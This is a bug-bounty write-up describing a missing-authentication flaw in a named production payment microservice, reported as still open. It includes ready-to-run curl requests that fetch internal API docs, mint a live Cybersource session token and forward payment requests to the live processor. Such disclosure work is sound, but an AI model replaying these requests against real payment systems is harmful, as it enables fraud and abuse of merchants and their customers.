---
title: 'Bypassing Access Controls: How I Found an Unauthenticated Payment Processing Endpoint (CVSS 8.5)'
subtitle: Overview
tags:
- Cybersecurity
- Bug Bounty
- Penetration Testing
- Web Security
- Ethical Hacking
published: '2026-09-18'
free: true
freedium_url: https://freedium-mirror.cfd/https://medium.com/@mgsa112233/bypassing-access-controls-how-i-found-an-unauthenticated-payment-processing-endpoint-cvss-8-5-02d972bcd57c
source_url: https://medium.com/@mgsa112233/bypassing-access-controls-how-i-found-an-unauthenticated-payment-processing-endpoint-cvss-8-5-02d972bcd57c
---

# Bypassing Access Controls: How I Found an Unauthenticated Payment Processing Endpoint (CVSS 8.5)

*Overview*

*Published Sep 18, 2026 · Free: Yes*

### Overview

During recent web application security research, I identified a critical vulnerability on a production payment microservice (`payments.itlp.c1.vanguard.com`). The application exposed multiple critical endpoints that processed real Cybersource payment operations without any server-side authentication.

The sole mechanism protecting these endpoints was a CORS `Origin` header—a browser-only restriction that is trivially bypassed using command-line tools like `curl`.

### Vulnerability Details

- **Vulnerability Classes:**
- CWE-306: Missing Authentication for Critical Function
- CWE-200: Exposure of Sensitive Information
- **CVSS 3.1 Score:** 8.5 (High) (`AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:H/A:N`)
- **Status:** Triaged / Open

### Steps To Reproduce

### 1. Confirming Public OpenAPI Schema

The OpenAPI documentation was completely public without requiring authentication, exposing internal routes (`ISA`, `JISA`, `GA`, `SIPP`), `vgNumber` formats, and 3DS flows:

Bash

```rust
curl -sS 'https://payments.itlp.c1.vanguard.com/v3/api-docs'
```

### 2. Minting a Live Cybersource Session

Sending an unauthenticated POST request to the microforms session endpoint successfully returned a live, signed RS256 `captureContext` JWT containing the merchant's JWK and allowed card networks (`VISA`, `MASTERCARD`, `MAESTRO`):

Bash

```rust
curl -sS \
  -H 'Content-Type: application/json' \
  -H 'Origin: https://payments.itlp.c1.vanguard.com' \
  -d '{"amount":"10.00","currency":"GBP","product":"ISA"}' \
  'https://payments.itlp.c1.vanguard.com/api/v1/microforms/session'
```

### 3. Reaching the Live Payment Processor

Forwarding a payment request directly to the processor without any user session or authentication token returned real, valid transaction IDs from Cybersource:

Bash

```rust
curl -sS \
  -H 'Content-Type: application/json' \
  -d '{
    "transientToken": "not-a-real-token",
    "amount": "1.00",
    "currency": "GBP",
    "referenceNumber": "H1-RESEARCH-NO-CHARGE",
    "product": "ISA",
    "vgNumber": "VG000000-001",
    "paymentRouteType": "Single Payment"
  }' \
  'https://payments.itlp.c1.vanguard.com/api/v1/microforms/process-payment'
```

_Response:_ Real transaction IDs returned (e.g., `7892376939806836504896`), confirming the endpoint successfully communicated with the live Cybersource gateway.

### Impact

An unauthenticated attacker could leverage these flaws to:

- **Obtain Live Merchant Credentials:** Extract signed JWTs and active card network configurations outside the intended frontend application.
- **Forward Arbitrary Payment Requests:** Reach the live Cybersource processor directly without investor verification.
- **Enumerate Internal Product Structures:** Map out account types, routing workflows, and parameter requirements to plan subsequent attacks.

### Ethics & Safety Statement

As ethical security researchers, responsible testing is our top priority:

- 🛑 **No real card data (PAN, CVV, expiry)** was used at any point.
- 🛑 **No financial charges** were completed or attempted.
- 🛑 **No Personally Identifiable Information (PII)** or investor accounts were accessed.
- Testing was halted immediately upon receiving transaction IDs that confirmed processor reachability.